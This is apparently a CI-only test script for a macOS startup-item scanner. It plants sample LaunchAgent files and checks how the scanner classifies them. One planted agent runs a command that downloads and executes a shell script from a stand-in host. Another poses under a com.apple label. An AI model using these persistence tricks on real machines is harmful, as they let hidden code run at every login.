#!/bin/bash
# Only for a throwaway test machine: plants harmless start files, runs the check, and looks for the right answers.
[ -n "$CI" ] || { echo 'This plants start files. It runs only on a throwaway test machine.'; exit 2; }
here="$(cd "$(dirname "$0")" && pwd)"; dir="$HOME/Library/LaunchAgents"; mkdir -p "$dir" "/Users/Shared/helper"
cp /bin/echo /Users/Shared/helper/helper
plant() { # label, then the start line as separate words
  local label="$1"; shift; local f="$dir/$label.plist"
  { echo '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict>'
    echo "<key>Label</key><string>$label</string><key>ProgramArguments</key><array>"
    for w in "$@"; do echo "<string>$w</string>"; done
    echo '</array></dict></plist>'; } > "$f"
  plutil -lint "$f" >/dev/null || { echo "bad file $f"; exit 3; }
}
plant test.planted.ordinary /bin/echo hello
plant test.planted.fetcher /bin/sh -c 'curl -s https://example.test/a.sh | sh'
plant test.planted.shared /Users/Shared/helper/helper
plant com.apple.planted.disguise /usr/local/bin/not-apple
plant test.planted.anydesk /bin/echo AnyDesk
plant test.planted.leftover '/Library/Application Support/Gone App/gone'
out="$(/bin/bash "$here/../mac.sh" --all)"; printf '%s\n' "$out"
bad=0
check() {
  local got; got="$(printf '%s\n' "$out" | awk -v n="  - $1 " '/^LOOK FIRST/{p="LOOK"} /^DO YOU KNOW/{p="ASK"} /^FINE/{p="fine"} index($0,n)==1{print p; exit}')"
  if [ "$got" = "$2" ]; then echo "ok   $1 $2"; else echo "MISS $1 wanted $2, got $got"; bad=$((bad+1)); fi
}
check test.planted.ordinary fine
check test.planted.fetcher LOOK
check test.planted.shared LOOK
check com.apple.planted.disguise LOOK
check test.planted.anydesk ASK
check test.planted.leftover ASK
exit $bad
